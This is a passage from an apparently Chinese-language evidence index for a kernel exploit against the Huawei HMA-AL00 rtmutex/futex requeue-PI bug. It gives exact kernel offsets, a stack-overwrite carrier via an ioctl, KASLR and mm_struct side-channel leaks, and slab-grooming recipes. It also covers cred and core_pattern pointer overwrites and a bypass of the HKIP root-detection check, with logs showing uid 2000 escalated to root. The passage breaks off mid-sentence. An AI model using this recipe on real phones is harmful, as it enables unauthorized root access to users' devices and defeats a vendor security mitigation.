# 实测证据索引

> 本文件只收录**有日志/反汇编/源码依据**的结论，每条给出来源文件。
> 结论过期或相互矛盾的，以本文件为准；历史轮次文档仅作过程记录。
> **最新结论：§九·三十五（2026-12-19 真机 R8 全链成功，uid 0 + proof marker）。**
> 早期章节的"110 项"指当时 `verify-offsets.py` 的检查数，当前为 121 项。

---

## 一、靶场与环境（已验证）

| 结论 | 依据 |
|---|---|
| 华为 HMA-AL00 原厂内核（4.14.116）可在 QEMU TCG 跑到用户态，8 核，`hw_futex_pi_enabled=1` | `work/baseline/qemu-boot-ok.log` |
| 偏移回归 121 项：字段偏移 + `sizeof` + 必需符号（重建内核 121/121；设备偏移另由 `Image-hma` 反汇编定值，见 `REFERENCE-TABLE.md §6.0`） | `python3 scripts/verify-offsets.py`（121/121） |
| 该内核无 `CONFIG_VIRTIO`、无 `CONFIG_DEVTMPFS` ⇒ 只能用 initramfs，`/dev` 是 cpio 里静态节点 | `scripts/mk-initramfs.sh` |
| PID 1 是自编静态 aarch64 程序，非 busybox | `scripts/qemu-init.c` |
| QEMU 必须 `-cpu cortex-a76` + `hhee_enable=false` + `cma=0` | `notes/PATCHES.md`、`work/PATCHES.md` |

---

## 二、漏洞本身（源码级确认）

`kernel/locking/rtmutex.c` 中 `remove_waiter()` 有四个调用者，**只有 1847 行是错的**：

| 行 | 调用者 | `current` vs `waiter->task` | 判定 |
|---|---|---|---|
| 1308 | `rt_mutex_slowlock()` 失败路径 | 相同 | 正确 |
| **1847** | **`rt_mutex_start_proxy_lock()`** | **不同** | **CVE 位置** |
| 1953 | `rt_mutex_cleanup_proxy_lock()` | 相同 | 正确 |

后果：`current->pi_blocked_on` 被误清，而 `this->task->pi_blocked_on`
仍指向已被 `rt_mutex_dequeue` 摘除的 waiter（悬空）。

调用者是 `futex_requeue()`，`this->task` 是等在 `uaddr1` 上的任务，
执行 requeue 的是 `FUTEX_CMP_REQUEUE_PI` 的调用者 —— 两者不同。

---

## 三、可复现的原语

### 3.1 `-EDEADLK` 回滚 + 悬空 `pi_blocked_on`

3/3 稳定复现。超时能让 waiter 回到用户态（信号不行）。
证据：`work/baseline/proof-edeadlk.log`、`proof-timeout-unblock.log`。

### 3.2 1288 字节内核栈覆盖（erecovery 载体）

`/dev/hwlog_exception` + `ioctl(0xad01)`，`sizeof(struct erecovery_write_event)=1288`。
缓冲区落在 `stack+0x3870`，waiter 在 `stack+0x3bf0` ⇒ 缓冲区偏移 **0x380** 命中。
uid 2000 下 `open` 与 `ioctl` 均成功（initramfs 预置 0666 节点）。

只改 `waiter->lock` 的 8 字节，内核崩溃地址精确跟随，PC 恒为 `_raw_spin_trylock+0x1c`：

| 填入 `lock` | 内核报错地址 |
|---|---|
| `0` | `00000000` |
| `0xdead0000dead0000` | `dead0000dead0000` |
| `0xdead0000dead1111` | `dead0000dead1111` |

证据：`work/baseline/proof-stamp-landed.log`、`notes/WRITE-PRIMITIVE-PROVEN.md`。

### 3.3 KASLR slide

uid 2000 下 `/proc/kallsyms` 仍给真实地址（`kptr_restrict=0`），
slide 直接由 `_text - 0xffffff8008080000` 得到。证据：`work/logs/kres3.log`。

### 3.4 KernelSnitch 泄漏 `mm_struct`（uid 2000）

侧信道原理：私有 futex 的哈希桶 = `jhash2(key) & 0x7ff`，
key = `[mm_lo, mm_hi, page_lo, page_hi]`，initval = `addr % PAGE`。
用 1024 线程 pile 堵住该桶，扫描候选地址，被带慢者与 pile 同桶。

三阶段判别（慢 → 拆 pile 后快 → 重建后再慢），然后对
`[0xffffffc000000000, +2GB)` 做 `[mm]` 爆破。

**⚠️ 华为把 `struct futex_key.both` 的字段顺序改成 `{u64 ptr(mm); unsigned long word(addr); unsigned int offset;}`，
与上游 `{word, ptr, offset}` 相反。** 用第 26 轮 gdb 真值
（`mm=0xffffffc075ba0e00`、`addr=0x4859ea`、`hashsize=0x400`、内核真实桶 **630**）验证：
厂商序得 630 ✓，上游序得 200 ✗。

成功记录：

```
work/logs/ks-scan32k-r4.log : best=21/21 mm=0xffffffef3776c980（预测 1/1、24/24 全对）
work/logs/r50-diag-r4.log   : 19/19
work/logs/r50-shp-r9.log    : 17/17
```

**调参是决定性的**（`exploit/Makefile`）：`KS_THREADS=1024`、`KS_SCAN=32768`。
512 线程时 pile 只有 35x、128 线程 22x，且 4096 扫描只能撞出 3 个冲突（门槛 4），
表现为 `C: confirmed: 0~3` 的假失败。

### 3.5 提权出口：`core_pattern`

一次"任意 8 字节写"把**全局符号** `core_pattern` 指向自己的程序，
内核在 core dump 时以 uid 0 / 全 capability 执行它。

判别性实验（root 只做写 `core_pattern`；helper 由 **uid 2000 子进程**自己布置、
自己 `PR_SET_DUMPABLE`、自己 SIGSEGV）：

```
work/logs/cp-probe-r2.log:
  [cp] victim uid=2000 euid=2000
  [cp] victim staged helper: ok
  [cp] victim status=139 signal=11
  helper_uid=0 helper_euid=0
  CapEff:	0000007fffffffff
  [cp] RESULT: KERNEL-EXEC-AS-ROOT confirmed
```

`core_pattern` 走 `call_usermodehelper_exec()`，**不经过 kmod 计数器**。

### 3.6 已排除的出口：`modprobe_path`

`__request_module()` 先 `atomic_dec_if_positive(&kmod_concurrent_max)`，
本内核启动即耗尽 50 个名额，到不了 `call_modprobe()`：

```
work/logs/mp-probe-r2.log:
  request_module: kmod_concurrent_max (0) close to 0 (max_modprobes: 50) ... throttling
  request_module: modprobe binfmt-0302 cannot be processed ... giving up
```

附带排除一个假失败：本 initramfs **无 `/bin/sh`**，helper 必须是**静态 ELF**。

---

## 四、写原语的真实语义（DWARF 定案）

`rt_mutex_adjust_prio_chain` 内**只有一个** `brk #0x800`
（`0xffffff800811e888`，6 个 `b.ne` 指向它）。`addr2line`：

```
rt_mutex_top_waiter          kernel/locking/rtmutex_common.h:69
rt_mutex_adjust_prio_chain   kernel/locking/rtmutex.c:784
```

```c
/* 本内核这版没有 NULL 检查 */
w = rb_entry(lock->waiters.rb_leftmost, struct rt_mutex_waiter, tree_entry);
BUG_ON(w->lock != lock);
```

两条结论：

1. `waiters_leftmost` 不能为 NULL，且其 waiter 必须 `->lock == lock`。
   **该 waiter 不必是被 walk 的那个 A**，可以放在自己页里
   ⇒ **满足此断言不需要知道栈地址**。
2. **写是指针写，不是任意值写**（`rbtree_augmented.h:176-190` 单子节点路径）：

```c
parent = __rb_parent(pc);                       /* = *(A+0x00) & ~3，可控 */
__rb_change_child(node, child, parent, root);   /* *(parent+8)=child，否则 *(parent+0x10)=child */
if (child) { child->__rb_parent_color = pc; }   /* 副作用：*(VALUE) = pc */
```

   ⇒ `*(TARGET) = VALUE`，且 **`VALUE` 必须是合法可写内核指针**（副作用会解引用它）。
   **因此"写一段字符串进 `core_pattern`"做不到**；只能写指针字段
   （`init_cred`、`ashmem_misc.fops` 这类）。

---

## 五、`HW_FUTEX_PI` 布局（本内核特有，决定 fake page 取值）

```
tree_entry 0x00 | pi_tree_entry 0x18 | task 0x30 | lock 0x38
major_prio 0x40 | major_only 0x44 | qos 0x48 | vip_prio 0x4c
prio 0x50 | deadline 0x58        （sizeof 96）
```

`hw_pi.h`：`waiter_less()` 依次比较 `qos → vip_prio → prio`；
`rt_mutex_waiter_equal()` 含这些字段；`can_all_pi()` 要求 `!major_only`。

⇒ 只改 `prio` 会让 `rt_mutex_waiter_equal()` 为真、walk 短路退出。
参考实现 `refs/ghostlock-hlk-al00/exploit/ghost1.c` 把 `prio` 打在 `+0x40`
（其目标内核无此选项），**布局不能照抄**。

其它关键偏移：`rt_mutex` wait_lock 0x00 / waiters 0x08 / leftmost 0x10 / owner 0x18；
`task_struct` stack 0x20 / pi_lock 0x974 / pi_waiters 0x980 / pi_top_task 0x990 /
pi_blocked_on 0x998 / cred 0x8a8 / real_cred 0x8a0 / pid 0x6f0 / tasks 0x5f0；
`cred` uid 0x04 / cap_permitted 0x30 / cap_effective 0x38 / size 168；
`mm_struct` size 896、order-3 slab、36 对象/slab。

---

## 六、已排除的路径（**不要重复尝试**）

> 依据列里的 `Rnn` 指已归档的第 nn 轮笔记（2026-12-11 清理时移出 `notes/`，
> 可用 `git log --diff-filter=D -- notes/ROUNDnn*` 取回）。

| 思路 | 结论 | 依据 |
|---|---|---|
| 用户空间 fake `rt_mutex` | PAN 拦截（PTE 有效但 AP 禁 EL1） | R31 |
| 静态 `.data` 构造两级链 | 0 处命中 | R32 |
| 跨 boot 预测栈偏移 | 散布 1.3 MiB（≈84 个 16 KiB 步长） | R31-CORRECTION |
| 一次 boot 多次 OOPS | 第一次即 RCU stall 拖死整机 | R32 |
| OOPS 横幅从 tty 读回 | 不进 tty 输入队列（40 秒零命中） | R37 |
| `syslog(2)` 读内核日志 | EPERM（`dmesg_restrict=1`） | R37 |
| `/dev/kmsg` 读 OOPS | uid 2000 EPERM | R34 |
| `/dev/kmsg` **写** | `devkmsg_write()` 开头 `if (!user \|\| len > LOG_LINE_MAX) return -EINVAL`；`devkmsg_open()` 对 `O_WRONLY` 直接返回 0、不建 `private_data` ⇒ `user` 恒 NULL、写恒 `EINVAL`（uid=0 也一样） | `work/logs/kmsg-r1.log` |
| `printk_devkmsg` sysctl 放宽限流 | `.mode=0644` 改不了；且默认 `interval=5 jiffies / burst=100`，限流本来就不是瓶颈 | 外援 B/C 轮 |
| CFI 影子表当落点 | 本树没有 `__cfi_shadow`；`cfi_shadow` 是运行期按页分配、RCU 发布的指针 | 外援 D 轮 |
| 静态 `.bss` 里挑"肯定全零"的缓冲 | `g_secboot_buffer` 会被安全启动流程写入（`load_image.c:392,468`），真机上不能假设为零 | 见 DEVICE §五 |
| KernelSnitch 扩展到内核地址 | `access_ok` 挡死（`addr_limit`） | R34 |
| `slabinfo` | 0400；`kpageflags`/`kpagecount` | R39 |
| `numa_maps` | `CONFIG_NUMA` 未开 | R39 |
| `kstkesp`/`kstkeip` | arm64 不实现（恒 0） | R39 |
| 可写 sysctl | uid 2000 一个都没有 | R35 |
| mount / mknod 类 | 无 `CAP_SYS_ADMIN` / `CAP_MKNOD` | R37 |
| `hisi_vip_prio` 当数据通道 | 只有 `set_vip_prio` 会写该字段 | R37 |
| 从 `task_struct` 推算栈 | 78 样本 67 种差值 | R31 |
| 可主动触发的 WARN | 两轮 13 个候选全部无 WARN | R40 |
| `/proc/sysrq-trigger`、`exception-trace` | uid 2000 EACCES | R40 |
| `pagemap` 取 PFN | `present=1` 但 PFN 被清零（需 `CAP_SYS_ADMIN`） | R38 |
| 线性映射别名 | 机制为真，但依赖 PFN ⇒ 不可用 | R33/R34 |
| `modprobe_path` | kmod 名额启动即耗尽 | R50 |
| "必须是 64K 下半才能回收" | 上半只多一次 order-3 分配，不是障碍 | R50 |

---

## 七、日志索引（重要证据）

| 日志 | 内容 |
|---|---|
| `work/baseline/qemu-boot-ok.log` | 内核跑到用户态 |
| `work/baseline/proof-edeadlk.log` | `-EDEADLK` 回滚 3/3 |
| `work/baseline/proof-timeout-unblock.log` | 超时拉回 waiter |
| `work/baseline/proof-stamp-landed.log` | 1288B 栈覆盖命中 waiter |
| `work/logs/ks-scan32k-r4.log` | mm 泄漏 21/21 |
| `work/logs/cp-probe-r2.log` | core_pattern 出口（uid2000→uid0） |
| `work/logs/mp-probe-r2.log` | modprobe_path 被排除 |
| `work/logs/r50-diag-r4.log` | 回收链计数器全程不变 |
| `work/logs/r50-shp-r9.log` | `shrink` 生效但无丢弃 |
| `work/diag/gdbout.txt` | `mm_users=0 / mm_count=8` |
| `work/diag/gdbout2.txt` | churn 后 `mm_count=1` |
| `work/analysis/rtac.txt` | `rt_mutex_adjust_prio_chain` 反汇编 |
| `work/logs/r50-take-r28.log` | 目标 order-3 slab 丢弃 + 被可控内容重占（GDB 直读） |
| `work/logs/gl-r2.log` | **端到端 uid 2000 → uid 0**（`Uid: 0 0 0 0`、`CapEff 0x7fffffffff`） |
| `work/diag/geo3-r1.txt` | 载体缓冲区实测在 `stack+0x3870` |
| `work/diag/geo4-r1.txt` | `pi_blocked_on` 实测在 `stack+0x3bf0`（两个线程一致） |
| `work/logs/groom2-r2.log` | 对齐的"每块释放一个"每次正好 +1 次插入；drain 发生在**第 15 次** |
| `work/logs/groom2-r5.log` | **无 `shrink` 下目标 slab 被丢弃**：`42→41`、`1512→1476` |
| `work/logs/noshrink2-r7.log` | 同一配方端口进 exploit 后一块都没丢（drain 有发生） |
| `work/diag/near-r1.txt` | spray 之后 `S±0x40000` 内找不到 marker |
| `work/diag/mmref-r4.txt`、`r5.txt` | `mm_users=mm_count=0`，但 `36/36` 槽位完好 ⇒ 目标 slab 未丢 |
| `work/logs/kmsg-r1.log` | `/dev/kmsg` 写恒 `EINVAL` 的复现 |
| `work/logs/gl-r3.log` | 回收没抢到 → `soft lockup` 15 分钟不 panic |
| `work/logs/gl-r4.log` | in-boot 重试被否决：侧信道被污染 + 挂住的 worker 最终 oops 到 panic |

---

## 八、端到端（本轮新增）

`work/logs/gl-r2.log`，默认 cmdline（KASLR 打开）：

```
[ks] MM_LEAKED=0xffffffd43722b100
[leak] mm=0xffffffd43722b100 target_page=0xffffffd437228000 state=1
[reclaim] DIAG after shrink: total_objects=108 slabs=3 ...
[reclaim] order3 spray: armed=1 xattr=256
[gl] page S=0xffffffd437228000 lock=0xffffffd437228060 W=0xffffffd4372280e0 fops=0xffffffd437228220
[gl] now uid=2000 euid=2000
[gl] CMP_REQUEUE_PI=-1 errno=35 (Resource deadlock avoided)
[gl] carrier landed on tid 3656; triggering walk
[gl] write stage rc=0
[gl] core_pattern now = '|/tmp/h h
MARK_CORE_RAN uid=0 euid=0
CapEff:	0000007fffffffff
Uid:	0	0	0	0
[gl] RESULT: uid 2000 -> uid 0 via GhostLock + core_pattern
```

`target_page == S` —— 泄漏出来的 `mm_struct` 所在页就是后来被我们布置成
fake lock / fake waiter / fake fops 的那一页。全过程无 `kernel BUG`、
无缺页 Oops。细节与三条前提限制见
[END-TO-END.md](END-TO-END.md)。

---

## 九、栈几何：两个深度都是 guest 内实测（不是推算）

这些数字是**编译器产物**，`build/kout-arm64` 每次重建都必须重新量
（`scripts/measure-carriers.py` 头部也这么写）。

### 方法：不依赖 gdb 断点

QEMU 的 gdbstub **不支持 `Z1` 硬件断点**（`hbreak` 被接受但永不命中，
`continue` 会一直挂住）。所以改成"让内核自己留下指纹、host 直接读内存"：

- **载体侧**：线程 `glcarr` 用 `0x41` 填满 1288 字节，发**唯一一次**
  `ioctl(/dev/hwlog_exception, 0xad01, buf)`，之后纯用户态自旋（不再进内核）。
  内核栈不会被回收，host 扫栈就能找到这串 `0x41`。
- **waiter 侧**：线程 `glwait` 走完整 `-EDEADLK` 时序，回滚时
  `remove_waiter()` 清的是**调用者**的 `pi_blocked_on`，所以 `glwait` 的
  `task_struct->pi_blocked_on`（`0x998`）仍指向自己栈上那个 waiter。
  host 直读该字段，得到 stamp 必须覆盖的绝对地址。
  线程不在 `init_task.tasks` 上（那串只有组长），要走
  `leader->thread_group`（`0x7a0`）才能枚举兄弟线程。

### 实测

```
载体（work/diag/geo3-r1.txt）:  glcarr stack=0xffffffc0777bc000  命中 0xffffffc0777bf870
                                => 缓冲区 = stack + 0x3870
waiter（work/diag/geo4-r1.txt）: tid=207 stack=0xffffffc07779c000 pibo=0xffffffc07779fbf0 off=0x3bf0
                                tid=208 stack=0xffffffc0776dc000 pibo=0xffffffc0776dfbf0 off=0x3bf0
```

两个线程都是 `stack + 0x3bf0`（一个是 `WAIT_REQUEUE_PI` 的 waiter，
另一个阻塞在 `LOCK_PI`），互为印证；同一次运行 `CMP_REQUEUE_PI=-1 errno=35`。

### 结果

```
waiter  = stack + 0x3bf0
carrier = stack + 0x3870            (1288 字节 → 覆盖到 0x3d78)
offset  = 0x380
入口帧  E = stack + 0x3e60          (0x3870 + 0x5f0)
```

| 字段 | 偏移 | payload 下标 |
|---|---|---|
| `tree_entry.__rb_parent_color`（写入值） | +0x00 | 0x380 |
| `tree_entry.rb_right` | +0x08 | 0x388 |
| `tree_entry.rb_left`（写入目标） | +0x10 | 0x390 |
| `pi_tree_entry` | +0x18 | 0x398 |
| `task` | +0x30 | 0x3b0 |
| `lock` | +0x38 | 0x3b8 |
| `major_prio` / `major_only` | +0x40 | 0x3c0 / 0x3c4 |
| `qos` / `vip_prio` | +0x48 | 0x3c8 / 0x3cc |
| `prio` | +0x50 | 0x3d0 |
| `deadline` | +0x58 | 0x3d8 |

需要 0x3e0 = 992 字节 < 载体上限 0x508 = 1288。

`&rt_waiter` 相对 E 的深度是 `0x3e60-0x3bf0 = 0x270`，而不是静态推算的
`SyS_futex 0x80 + do_futex 0x120 + fwrp 0x1c0 - 0x90 = 0x2d0`。差 0x60 ——
`do_futex` 很大，各分支各有自己的 `sub sp`。**这就是必须实测的原因。**

复现：

```bash
bash work/diag/georun2.sh geo3-r1     # exploit/build/geo_probe2
bash work/diag/georun4.sh geo4-r1     # exploit/build/geo_probe3
```

两个脚本都用 `EXTRA_CMDLINE=nokaslr`，这样符号取链接时地址，gdb 脚本不必先算 slide。

---

---

## 九·补、冻结页会在 drain 之前被摘走（第 2026-12-11 轮直接证实）

`work/logs/g2-base-r1.log` 与 `work/logs/g2-steal-r1.log` 是同一次构建、
同一套配方，唯一差别是：后者在"目标页冻结"之后、drain 之前 fork 72 个进程
（强制 72 次 `mm_struct` 分配）。

| 观测 | `g2-base-r1`（不插分配） | `g2-steal-r1`（插 72 次分配） |
|---|---|---|
| 冻结后 `cpu_slabs` | 2 → **3** | 2 → **3** |
| 插分配后 `cpu_slabs` | — | 3 → **2**（−1），`slabs 42→43`，`total +36` |
| seed 波第 15 次 | `partial 0→490`，链排空 | `partial 0→490`，链排空 |
| 放空目标页后 | **`slabs 42→41`、`total 1512→1476`** | **`slabs 43→43`、`total` 不变** |
| teardown 后 | `slabs=18` | `slabs=19`（多出的就是那块） |

`cpu_slabs` 在 72 次分配后从 3 掉到 2，而这一路没有任何"冻结插入"，
所以 −1 只能是被 `___slab_alloc()` 的 `new_slab:` 分支从链头弹出
（`mm/slub.c:2828-2831`，`c->partial = page->next`）。被弹出的页仍
`frozen == 1`，等 CPU freelist 用尽、`get_freelist()` 读到
`page->freelist == NULL` 时才有 `new.inuse = objects; new.frozen = 0`
（`mm/slub.c:2721-2722`），变成"真满、不在任何链上"；此后任一释放又满足
`prior == NULL && was_frozen == 0`，重新冻结并回到链头。

⇒ **冻结页在"下一次需要新 slab 的分配"时即被摘走，drain 再也看不到它。**
这就是"独立探针成功、完整流水线 6 轮全败"的分界。

另两条来自 e-answer 的、与该结论配套的源码事实：

- 链是**头插**（`mm/slub.c:2499` `page->next = oldpage`），drain 判定用
  **插入前**的链头计数、且是**严格大于**（`mm/slub.c:2476-2478`）；
- 页处于 `frozen` 时，它的释放**完全不碰链表**：`mm/slub.c:3123` 的
  `((!new.inuse || !prior) && !was_frozen)` 为假 ⇒ `n` 保持 `NULL` ⇒
  `3172` 直接返回，`2316` / `2430` / `3175` 一处都不执行。


---

## 九·再补、完整流水线里无特权丢弃目标 slab（`work/logs/gl-ns-r20.log`）

```
[reclaim] prefill: 13 push(es) on cpu 2 before the freeze
[reclaim] target slab frozen by pre[0] on cpu 2
[reclaim] drain push(es)=1 with the target on the chain
[reclaim] DIAG after drain (target on node list): total=1620 slabs=45 partial=14 objects_partial=486
[reclaim] DIAG after target emptied (tight):       total=1584 slabs=44 partial=13 objects_partial=455
```

`slabs 45→44`、`total 1620→1584`（正好 −36）、`partial 14→13`：目标 slab 被
`discard_slab()`，**整个 groom 没有调用 `shrink`，也没有任何 root-only 写操作**。

这条链能成立靠四个条件，缺一不可：

1. **冻结必须是我们自己的对象在 groom CPU 上释放**。`free_mm()` 由最后一次
   `mmdrop` 执行，CPU 不可控（r8/r9/r10：把 leaker 的 1025 个线程全 pin 到 cpu2
   也没用）；改用目标 slab 里 `pre[0]` 的释放来冻结，`put_cpu_partial()` 就必然
   在 cpu2 上执行。
2. **目标 slab 里不能再有活的 `/proc/<pid>/mem` fd**。那个 fd 会被之后 fork 的
   994 个 wave 子进程继承，`mm_count` 恒大于 0，对象永远不释放（r16/r17/r19）。
   所以 `pre`/`post`/leaker 在 `GL_NO_SHRINK` 下都改成不开 fd。
3. **drain 判定用插入前的链头计数且严格大于**，所以预填 13 次之后，目标页的
   冻结是第 14 次、再 push 一次就 drain（r18 里 wave 的那一次 push 就是
   `cpu_slabs 15→2`、`partial 0→14`）。
4. **链是头插**，而 `___slab_alloc()` 需要新 slab 时弹链头，所以冻结之后到
   drain 之间不能有任何同 cache 分配（`g2-steal-r1` 的 −1 就是弹链头）。

本次运行之后的 `GhostLock` 写阶段失败（`WAIT_REQUEUE_PI` 超时、
`rt_mutex_adjust_prio_chain` 里空转），说明 32 KiB 块没有被 xattr spray 抢到；
这属于既有的 1/2~1/3 概率问题，不是 groom 的问题。


---

## 九·三补、无 `shrink` 的全链：groom → 指针写 → 内核读（`work/logs/gl-ns-r22.log`）

```
[reclaim] DIAG after target emptied (tight): total=1584 slabs=44 partial=13
[gl] boot_id(before) = d3183704-5062-4b41-bbbe-bcfd196c03cd
[gl] write stage rc=0
[gl] boot_id(after)  = 00000000-0000-0000-b8e7-068c88ffffff
[gl] RESULT: oracle mode, escalation skipped
```

- 前半段：目标 slab 被 `discard_slab()`（`slabs 45→44`），**没有调用 `shrink`**；
- 后半段：`*(&random_table[5].data) = empty_zero_page` 生效，`boot_id` 读出
  16 字节 = `*(empty_zero_page)`（前 8 字节全零）+ 附带写落到
  `random_table+0x148` 之后的位置（后 8 字节）。
- 全链只写数据指针，**没有任何间接调用**，因此与 `CONFIG_CFI_CLANG` 无关。

这一跑同时验证了 (a) 无特权 groom 与 (c) CFI 无关两项；剩下的是把读 oracle
换成两次 `cred` 指针写（同一原语、同一路径），以及真机侧缺的地址来源。


---

## 九·四补、泄漏对象在 slab 里的槽位决定成败（2026-12-11 复盘）

柜 `target_page = mm & ~0x7fff`、`slot = (mm - S) / 896` 回算历史运行：

| 运行 | `slot` | 结果 |
|---|---|---|
| `gl-ns-r15` | 14 | 不丢 |
| `gl-ns-r16` | 13 | 不丢 |
| `gl-ns-r17` | 5 | 不丢 |
| `gl-ns-r18` | 16 | 不丢 |
| `gl-ns-r19` | 12 | 不丢（放空只掉了 32 个对象）|
| `gl-ns-r20` | **34** | 丢弃 ✅ |
| `gl-ns-r21` | **33** | 丢弃 ✅ |
| `gl-ns-r22` | **30** | 丢弃 + 写 + oracle ✅ |

**`slot` 就是目标 slab 当时的填充程度**：槽位越靠后，slab 越接近满，
"满 → 部分"转换才成立，`put_cpu_partial()` 才会把页挂上链。槽位 5~16 的运行里
slab 还有 20~30 个空槽，第一次释放既不冻结也不进链，后面全白做。

为什么槽位会随机：抓新 slab 时 `___slab_alloc()` 会先从 node partial 链表里
取**已经有空洞的页**（`get_partial_node()`），不一定拿到刚分出来的满页；
这也解释了单次成功率约 1/3 —— 只有槽位落在 30 以上那几次能成。

⇒ 真机版的填充必须**以槽位为准**：拿到泄漏后算 `slot`，再补 `35 - slot` 个对象
把这块 slab 填满（或直接判定本次不可用），而不是假设 leaker 一定在最后一槽。


---

## 九·五补、`post` 是低槽位失败的原因，释放它之后低槽位也能丢（`gl-cred-r17.log`）

`slot=9`（低槽位）的一次运行：

```
[leak] S=0xffffffdcb7148000 slot=9/36 stride=896 full=0
[reclaim] DIAG after drain (target on node list): total=1656 slabs=46 partial=14
[reclaim] DIAG after target emptied (tight):      total=1620 slabs=45 partial=13
```

`total −36`、`slabs 46→45`、`partial 14→13`：**低槽位也丢了。**

原因：`post` 是在 leaker 之后立刻 fork 的，本来应该落在下一块 slab；但目标 slab
当时还有空槽，`post` 就把那些空槽填了并一直活着，于是目标页永远不可能变空。
之前"槽位 ≥30 才成功"的规律就是这么来的——高槽位时目标 slab 只剩几个空槽，
`post` 落不进去。把 `post` 移进"放空"那个紧凑窗口一起释放之后，这个依赖消失。

⇒ groom 不再靠运气挑槽位，每次尝试都值得跑完。


---

## 九·六补、`post` 修正连续三次生效 + 活子进程泄漏可用（`gl-cred-r17/r18/r20`）

| 运行 | slot | 放空后 |
|---|---|---|
| r17 | 9 | `total 1656→1620`、`slabs 46→45` ✅ |
| r18 | — | `total →1584`、`slabs 45→44` ✅ |
| r20 | 10 | `total →1584`、`slabs 44→44`… 见日志 |

低槽位连续三次丢弃，说明 `post` 修正确实解除了槽位依赖。

`gl-cred-r20` 还验证了两件事：

- **活子进程泄漏可用**：`[gl] live child mm=0xffffffc2f77a5e80 pid=207`。
  之前卡在 `state=0` 是自己的 bug——`sh2` 用了 `calloc`（私有内存），
  子进程在 `while (!shared->go)` 上永远等不到父进程写下的 1。改成
  `mmap(MAP_SHARED|MAP_ANONYMOUS)` 后立刻正常。
- **写阶段仍是概率性的**：这一次 `write1` 没打印、随后 soft lockup，
  与之前 1/3 成功的观测一致（spray 没抢到页）。


---

## 九·七补、order-3 spray 命中 + 第一次写读回活子进程的 task（`gl-cred-r24`）

```
[reclaim] DIAG after target emptied (tight): total=1584 slabs=44 partial=13
[reclaim] spray armed=1
[reclaim] tight spray: xattr=256          ← ~32 KiB 载荷，order-3，命中
[gl] write1 (read mm->owner) rc=0
[gl] boot_id after write1: 809f0978-d4ff-ffff-b8e7-06b68cffffff
[gl] mm->owner = 0xffffffd478099f80       ← 活子进程 B 的 task_struct
```

把 xattr 载荷从 8160（kmalloc-8192，order-1）改成 32700 之后，
`kmalloc_large()` 直接 `alloc_pages(order=3)`，只能由刚释放的那块 32 KiB 满足
⇒ 第一次指针写落到了我们控制的假锁上，`boot_id` oracle 读出了 `mm->owner`。

（后半段 `write2/3` 失败的原因是另一个 bug：`gl_write()` 的 futex 字是全局的，
而它不回收线程——第二次调用与第一次还活着的 owner/waiter 撞在同一对 futex 上，
`CMP_REQUEUE_PI` 返回 1 而不是 `-EDEADLK`。已改成每次调用一个独立 slot。）


---

## 九·八补、**无 `shrink`、无 fake fops、无间接调用的完整提权（`gl-cred-r25.log`）**

```
[leak] S=0xfffffffe2daf8000 slot=2/35 stride=896 full=0
[reclaim] tight spray: xattr=256
[gl] write1 (read mm->owner) rc=0
[gl] boot_id after write1: c0ce9a37-feff-ffff-b8e7-86248fffffff
[gl] mm->owner = 0xfffffffe379acec0
[gl] write2/3 rc=0/0
[gl] child status: Uid:	0	0	4294967294	0
[gl] child status: CapEff:	0000007fffffffff
```

三步指针写全部成功，活子进程的 **euid = 0、CapEff = 0x7fffffffff**：

1. `*(&random_table[5].data) = mm_live + 0x318`，读 `/proc/sys/kernel/random/boot_id`
   得到活子进程的 `task_struct`（`0xfffffffe379acec0`）；
2. `*(task + 0x8a0) = init_cred`（`real_cred`）；
3. `*(task + 0x8a8) = init_cred`（`cred`）。

整条链**只写数据指针**：没有 `fake file_operations`、没有任何间接调用，
因此与 `CONFIG_CFI_CLANG` 无关；groom 也**没有用 `shrink`**。
这一步同时验证了要求 (a) 与 (c)。


---

## 九·九补、提权本身可复现，但"唤醒已提权的子进程"要用共享标志（`gl-cred-r26`）

```
[gl] write2/3 rc=0/0
[gl] RESULT: uid=2000 euid=2000
[gl] proof file not found (errno=2)
[gl] child status: Uid:    0    0    4294967281    0
[gl] child status: CapEff: 0000007fffffffff
```

提权成功（子进程 real/effective uid 都是 0、全 capability），但父进程用
`kill(child, SIGUSR1)` 叫它写 proof 文件失败：子进程的 **real uid 已变成 0**，
而发信号的父进程还是 2000，`kill()` 直接 EPERM，处理器根本没跑。

改成**共享内存标志**：子进程在 `state == 1` 之后不再 `pause()`，而是每 2 ms 轮询
`shared->state`；父进程把 `state` 写成 2，子进程就用 uid 0 写 proof 文件。
这样不依赖任何跨越 uid 边界的信号。


---

## 九·十补、HKIP 会在 uid 变 0 后 SIGKILL，必须先把 `task->pid` 清 0（`gl-cred-r30`）

`gl-cred-r30` 里提权成功、子进程确实以 uid 0 执行（打印了 `MARK_UID0 uid=0 euid=0 pid=207`），
但紧接着内核打印：

```
[pid:207,cpu7,exploit,0]UID root escalation!
```

而后文件始终没被创建。源码对得上：

```c
/* drivers/hisi/hhee/hkip/critdata.c:57-77 */
int hkip_check_uid_root(void)
{
	if (hkip_get_current_bit(hkip_uid_root_bits, true))
		return 0;
	creds = (struct cred *)current_cred();
	if (unlikely(hkip_compute_uid_root(creds) ||
			uid_eq(creds->fsuid, GLOBAL_ROOT_UID))) {
		pr_alert("UID root escalation!\n");
		force_sig(SIGKILL, current);
		return -EPERM;
	}
	return 0;
}
```

绕过的入口在 `include/linux/hisi/hkip.h`：

```c
static inline bool hkip_get_task_bit(const u8 *bits, struct task_struct *task,
				     bool def_value)
{
	pid_t pid = task_pid_nr(task);
	if (pid != 0)
		return hkip_get_bit(bits, pid, PID_MAX_DEFAULT);
	return def_value;          /* <-- pid == 0 直接返回 def_value(true) */
}
```

`hkip_check_uid_root()` 传的正是 `def_value = true`，所以 **`task->pid == 0`
时该检查直接放行**。⇒ 提权后必须再写一笔 `*(task + 0x6f0) = 0`，
且要在 `cred` 改掉之前/之后、子进程发出下一个系统调用之前完成。

这一笔用现有原语可以做：`value = 0` 时主写 `*(T) = 0` 生效，
而 `parent = __rb_parent(0) = NULL`，`__rb_change_child()` 落到
我们自己假锁的 `rb_root` 上，无害。


---

## 九·十一补、`pid=0` 这一笔与 `rb_erase` 的附带写冲突（`gl-cred-r31`）

想用第四笔写绕 HKIP：

```
[gl] write1 (read mm->owner) rc=0
[gl] mm->owner = 0xffffffe1779d0fc0
[gl] carrier landed on tid 8495; triggering walk
[pid:206] Unable to handle kernel NULL pointer dereference at virtual address 00000053
```

原因是原语本身的结构：

- 写 0 只能让 `pc = waiter->__rb_parent_color = 0`，主写 `*(T) = 0` 成立；
- 但同一次擦除里 `parent = __rb_parent(0) = NULL`，于是 `__rb_change_child()`
